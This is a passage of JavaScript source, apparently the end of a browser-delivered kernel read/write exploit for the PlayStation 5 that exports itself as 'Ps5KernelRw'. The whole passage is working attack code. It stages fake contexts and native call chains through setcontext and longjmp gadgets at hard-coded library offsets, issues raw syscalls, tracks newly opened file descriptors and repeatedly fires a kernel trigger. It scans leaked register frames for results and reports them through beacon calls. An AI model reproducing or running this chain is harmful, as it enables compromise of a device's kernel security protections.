        batchTask([{ sysno: 78, args: [scratch_addr, 0x80000, stage.backing + 0xdb40, 0, 0, 0] }], {
          pre: () => {
            for (let i = 0; i < 32; i++) stage_raw[0xdb40 + i] = 0x55;
          },
          post: () => {
            let changed = 0;
            for (let i = 0; i < 32; i++) if (stage_raw[0xdb40 + i] !== 0x55) changed++;
            scratch_ok = changed > 0;
          },
        }),
        batchTask(
          [
            { sysno: 416, args: [14, stage.backing + 0xd600, stage.backing + 0xd700, 0, 0, 0] },
            { sysno: 416, args: [14, 0, stage.backing + 0xd780, 0, 0, 0] },
            { sysno: 340, args: [3, stage.backing + 0xd6c0, 0, 0, 0, 0] },
          ],
          {
            pre: () => {
              for (let i = 0; i < 0x20; i++) {
                stage_raw[0xd600 + i] = 0;
                stage_raw[0xd700 + i] = 0xaa;
                stage_raw[0xd780 + i] = 0xaa;
              }
              for (let i = 0; i < 16; i++) stage_raw[0xd6c0 + i] = 0;
              putQ(0xd600, ctxLkb + 0xf890);
            },
            post: () => {
              sig_ok = q64at(0xd780) === BigInt(ctxLkb + 0xf890);
            },
          },
        ),
        batchTask(
          [
            { sysno: 83, args: [0, stage.backing + 0xd600, 0, 0, 0, 0] },
            { sysno: 83, args: [0, 0, stage.backing + 0xd680, 0, 0, 0] },
          ],
          {
            pre: () => {
              putQ(0xd600, 0);
              putQ(0xd608, 50);
              putQ(0xd610, 0);
              putQ(0xd618, 50);
              for (let i = 0; i < 0x20; i++) stage_raw[0xd680 + i] = 0;
            },
            post: () => {
              timer_armed = q64at(0xd690) !== 0n || q64at(0xd698) !== 0n;
            },
          },
        ),
        jsTask(() => {
          if (!scratch_ok || !sig_ok || !timer_armed) {
            failEarly('SETUP');
            return null;
          }
          note(`setup ok scrOk=${scratch_ok} sigOk=${sig_ok} timer=${timer_armed}`);
          return null;
        }),
        batchTask([], {
          pre: () => {
            buildChainTail();
            const ops = [];
            for (let k = 0; k < 8; k++) {
              const tOff = 0x10000 + k * 0x20;
              const slotAddr = scratch_addr + (k + 1) * 0x4000 + 0x3f00;
              const nextU = k + 1 < 8 ? stage.backing + 0x1c400 + (k + 1) * 0x500 : stage.backing + U_JS_OFF;
              putQ(tOff, ctxG1);
              putQ(tOff + 8, nextU);
              putQ(tOff + 0x10, ctxSetcontext);
              ops.push({ fn: ctxMemcpyAddr, args: [slotAddr, stage.backing + tOff, 24] });
            }
            tasks[task_index].ops = ops;
          },
        }),
      );
      const openWithDiffTasks = (buildOps, cb) => {
        const pairRef = { preList: [] };
        const pre = { t: 'snap', c: 0, all: [], isPreSnap: true, pairRef };
        const post = { t: 'snap', c: 0, all: [], isPostDiff: true, pairRef };
        const run = batchTask([], {});
        run.pre = () => {
          run.ops = buildOps();
        };
        post.fnAfter = (nw) => cb(nw);
        return [pre, run, post];
      };
      tasks.push(
        jsTask(() => {
          const t1 = openWithDiffTasks(
            () => [{ sysno: 482, args: [1, 0x202, 0x1ff, 0, 0, 0] }],
            (nw) => {
              cmd_shm_fd = nw.length ? nw[0] : -1;
            },
          );
          const t2 = openWithDiffTasks(
            () => [{ fn: ctxLkb + 0x27a30, args: [stage.backing + 0xda00, 2, 0] }],
            (nw) => {
              gc_fd = nw.length ? nw[0] : -1;
            },
          );
          const t3 = openWithDiffTasks(
            () => [{ sysno: 482, args: [1, 0x202, 0x1ff, 0, 0, 0] }],
            (nw) => {
              victim_fd = nw.length ? nw[0] : -1;
            },
          );
          tasks.splice(
            task_index + 1,
            0,
            ...t1,
            ...t2,
            ...t3,
            jsTask(() => {
              note(`fds shm=${cmd_shm_fd} gc=${gc_fd} vic=${victim_fd}`);
              if (cmd_shm_fd <= 0 || gc_fd <= 0 || victim_fd <= 0) {
                failEarly('FDS');
                return null;
              }
              runFullP730Krw();
              return null;
            }),
          );
          return null;
        }),
      );
      runner = {
        pre: () => {
          const T = tasks[task_index];
          if (!T) return safeNoop();
          if (T.t === 'js') return safeNoop();
          if (T.t === 'snap') {
            const wArg = s2BuildFstatBatch(3 + T.c * 24, 24);
            return { wArg, wFn: ctxSetcontext };
          }
          if (T.t === 'batch') {
            if (T.pre) T.pre();
            if (!T.ops || !T.ops.length)
              T.ops = [{ fn: ctxMemsetAddr, args: [stage.backing + 0xdbf0, 0, 8] }];
            const b = buildNativeChain(T.ops);
            return { wArg: b || stage.backing + U_CALL_OFF, wFn: ctxSetcontext };
          }
          if (T.t === 'sys') {
            if (T.sub === 'clear') {
              const ops = [];
              for (let k = 0; k < 8; k++)
                ops.push({ fn: ctxMemsetAddr, args: [scratch_addr + (k + 1) * 0x4000, 0, 0x3f00] });
              const b = buildNativeChain(ops);
              return { wArg: b || stage.backing + U_CALL_OFF, wFn: ctxSetcontext };
            }
            if (T.sub === 'run') {
              if (T.preRun) T.preRun();
              buildChainTail();
              const a = T.args;
              for (let k = 0; k < 8; k++) {
                const isTgt = !T.single || k === 0;
                const uOff = 0x1c400 + k * 0x500;
                writeUBase(uOff);
                stage_write64(stage_view, uOff + 0x48, isTgt ? (a[0] !== undefined ? a[0] : 0) : 0x77770000);
                stage_write64(stage_view, uOff + 0x50, isTgt ? (a[1] !== undefined ? a[1] : 0) : 0);
                stage_write64(stage_view, uOff + 0x58, isTgt ? (a[2] !== undefined ? a[2] : 0) : 0);
                stage_write64(stage_view, uOff + 0x60, isTgt ? (a[3] !== undefined ? a[3] : 0) : 0);
                stage_write64(stage_view, uOff + 0x90, isTgt ? (a[3] !== undefined ? a[3] : 0) : 0);
                stage_write64(stage_view, uOff + 0x68, isTgt ? (a[4] !== undefined ? a[4] : 0) : 0);
                stage_write64(stage_view, uOff + 0x70, isTgt ? (a[5] !== undefined ? a[5] : 0) : 0);
                stage_write64(stage_view, uOff + 0x78, isTgt ? T.sysno : 20);
                stage_write64(stage_view, uOff + 0xe0, ctxTramp);
                stage_write64(stage_view, uOff + 0xf8, scratch_addr + (k + 1) * 0x4000 + 0x3f00);
              }
              return { wArg: stage.backing + 0x1c400, wFn: ctxSetcontext };
            }
            const ops = [];
            for (let k = 0; k < 8; k++) {
              ops.push({
                fn: ctxMemcpyAddr,
                args: [stage.backing + 0x8c00 + k * 0x1400, scratch_addr + (k + 1) * 0x4000 + 0x2b00, 0x1400],
              });
            }
            const b = buildNativeChain(ops);
            return { wArg: b || stage.backing + U_CALL_OFF, wFn: ctxSetcontext };
          }
          return safeNoop();
        },
        post: () => {
          const T = tasks[task_index];
          if (!T) return { done: true, verdict: 'KRW_NO_TASKS', kind: 'fail' };
          if (!time_aborted && Date.now() - start_ms > 30000) {
            const isEnd = T.t === 'js' && T.fn && T === tasks[tasks.length - 1];
            if (!isEnd) {
              time_aborted = true;
              failEarly('TIME_BUDGET');
              return { next: true };
            }
          }
          if (T.t === 'snap') {
            for (let fd = 3 + T.c * 24; fd < 3 + (T.c + 1) * 24; fd++) if (s2FstatIsOpen(fd)) T.all.push(fd);
            T.c++;
            if (T.c < 3) return { next: true, sameTask: true };
            let nwList = [];
            if (T.isPostDiff) {
              const preL = (T.pairRef && T.pairRef.preList) || [];
              nwList = T.all.filter((fd) => preL.indexOf(fd) < 0);
              if (T.fnAfter) T.fnAfter(nwList);
            } else if (T.isPreSnap) {
              if (T.pairRef) T.pairRef.preList = T.all.slice();
            }
            task_index++;
            return { next: true };
          }
          if (T.t === 'js') {
            const r = T.fn ? T.fn() : null;
            if (r && r.done) return r;
            task_index++;
            return { next: true };
          }
          if (T.t === 'batch') {
            if (T.post) T.post();
            task_index++;
            return { next: true };
          }
          if (T.t === 'sys') {
            if (T.sub === 'clear') {
              T.sub = 'run';
              return { next: true };
            }
            if (T.sub === 'run') {
              T.sub = 'copy';
              return { next: true };
            }
            const expectRip = BigInt(ctxTramp + 5);
            const scanN = T.single ? 1 : 8;
            for (let k = 0; k < scanN; k++) {
              const base = 0x8c00 + k * 0x1400,
                end = base + 0x1400 - 0x120;
              for (let u = base; u <= end; u += 8) {
                if (stage_view.getBigUint64(u + 0x108, true) !== 0x480n) continue;
                if (stage_view.getBigUint64(u + 0xe0, true) !== expectRip) continue;
                T.accVals.push(stage_view.getBigUint64(u + 0x78, true).toString(16));
                if (T.single) break;
              }
            }
            T.tries++;
            if (T.accVals.length >= (T.minF || 2) || T.tries >= 40) {
              const hm = new Map();
              for (const v of T.accVals) hm.set(v, (hm.get(v) || 0) + 1);
              let mode = '0',
                bestN = 0;
              for (const [k, cnt] of hm)
                if (cnt > bestN) {
                  bestN = cnt;
                  mode = k;
                }
              T.result = BigInt('0x' + mode);
              T.ok = T.accVals.length > 0;
              T.frames = T.accVals.length;
              T.sub = 'clear';
              T.tries = 0;
              T.accVals = [];
              if (T.onDone) T.onDone(T);
              task_index++;
            } else {
              T.sub = 'clear';
            }
            return { next: true };
          }
          task_index++;
          return { next: true };
        },
      };

      //#region K1 trigger loop
      for (let si = 0; si < stL.length; si++) {
        let wArg = stage.backing + JMPBUF_ORIG;
        let wFn = si === 0 ? sjAddr : ljAddr;
        if (true && stL[si] === 'k10') {
          const kr = runner.pre();
          wArg = kr.wArg;
          wFn = kr.wFn;
        } else if (stL[si] === 'lj') {
          stage_write64(stage_view, wOff + 16, ljAddr);
        }
        stage_write64(stage_view, wOff + 8, wArg);
        stage_write64(stage_view, wOff + 16, wFn);
        triggerK1(wArg, wFn);
        if (stL[si] === 'sj') {
          const rip = readStageQword(JMPBUF_ORIG);
          const rsp = readStageQword(JMPBUF_ORIG + 0x10);
          const cw = stage_view.getUint16(JMPBUF_ORIG + 0x40, true);
          const mx = stage_view.getUint16(JMPBUF_ORIG + 0x44, true);
          const ok = rip >= module && rip < module + 0x8000000 && rsp && cw > 0 && mx > 0;
          beacon(
            'V86-SJ',
            `ok=${ok}|rip=0x${hex64(rip)}|rsp=0x${hex64(rsp)}|cw=0x${hex32(cw)}|mx=0x${hex32(mx)}`,
          );
          flush_beacons();
          if (!ok) break;
        } else if (stL[si] === 'lj') {
          beacon('V86-LJ', 'returned');
          flush_beacons();
        } else if (true && stL[si] === 'k10') {
          const kr = runner.post();
          if (kr && kr.done) {
            flush_beacons();

            k1ClonePtr = 0;
            verdict(kr.verdict, kr.kind);
            return;
          }
          stL.splice(si + 1, 0, 'k10');
          flush_beacons();
        }
      }
      k1ClonePtr = 0;
      beacon('V86-DONE', 'no capture');
      flush_beacons();

      verdict('CTXLIB_INCOMPLETE', 'fail');
      return;
    } catch (e) {
      k1ClonePtr = 0;
      beacon('KRW-EXC', String((e && e.stack) || e).slice(0, 240));
      flush_beacons();
      verdict(
        'KRW_EXC_' +
          String((e && e.message) || e)
            .slice(0, 40)
            .replace(/[^A-Za-z0-9_]/g, '_'),
        'fail',
      );
      return;
    }
  }

  window.Ps5KernelRw = { run };
})();
